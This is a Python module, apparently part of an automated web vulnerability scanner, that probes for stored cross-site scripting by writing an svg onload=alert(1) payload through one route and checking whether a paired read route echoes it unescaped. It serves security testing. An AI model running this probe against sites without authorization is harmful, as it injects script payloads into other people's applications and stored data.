"""Stored XSS: a value written through one route (POST/PUT/PATCH) is later rendered unescaped by a different
GET route. Exploitable only if the exact payload comes back verbatim in HTML from the paired read route --
same proof bar as reflected XSS (see xss.py), just with a write step first.

The write route and its param are the usual (route, param); the read route travels in ctx["others"]["_reader"]
(see scan.py's _stored_xss_targets, which builds that pairing) rather than as a third positional argument, so
it flows through the same ctx plumbing every other playbook already uses (ctx_of/with_ctx in base.py).
"""
import httpx

from . import base as pb
from ..routes import PATH_PARAM as PLACEHOLDER

NAME, LABEL = "stored_xss", "stored cross-site scripting"
PAYLOAD = "<svg secagent-stored-xss onload=alert(1)>"
PAYLOADS = [PAYLOAD]


def _fill(route: str) -> str:
    return PLACEHOLDER.sub("1", route)


def _reader_of(ctx) -> str | None:
    return (ctx or {}).get("others", {}).get("_reader")


def make_exploit(route, param, payload=PAYLOAD, legit="hello", cfg=None, ctx=None):
    reader = _reader_of(ctx)
    e = pb.with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit,
                     "reader": reader}, ctx)
    e["others"] = {k: v for k, v in e.get("others", {}).items() if k != "_reader"}
    return e


def _write(base, route, param, value, c):
    others = {k: v for k, v in (c.get("others") or {}).items() if k != "_reader"}
    return pb.send(base, route, param, value, method=c.get("method", "POST"), loc=c.get("loc", "form"), others=others)


def _read_has(base, reader, needle) -> bool:
    r = httpx.get(base + _fill(reader), timeout=5)
    return "text/html" in r.headers.get("content-type", "") and needle in r.text


def probe(base, route, param, cfg=None, ctx=None) -> str:
    reader = _reader_of(ctx)
    if not reader:
        return "skipped"
    c = pb.ctx_of(ctx or {})
    try:
        _write(base, route, param, PAYLOAD, c)
        return "candidate" if _read_has(base, reader, PAYLOAD) else "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base, exploit, cfg=None) -> dict:
    reader = exploit.get("reader")
    if not reader:
        return {"exploited": False, "legit_ok": True, "summary": "no paired read route"}
    c = pb.ctx_of(exploit)
    try:
        _write(base, exploit["route"], exploit["param"], exploit["payload"], c)
        exploited = _read_has(base, reader, exploit["payload"])
        legit = _write(base, exploit["route"], exploit["param"], exploit["legit"], c)
        return {"exploited": exploited, "legit_ok": legit.status_code < 500,
                "summary": f"payload stored and reflected unescaped at {reader}={exploited}, "
                           f"legit write status={legit.status_code}"}
    except httpx.HTTPError as e:
        return {"exploited": False, "legit_ok": False, "summary": f"{type(e).__name__}: {e}"}
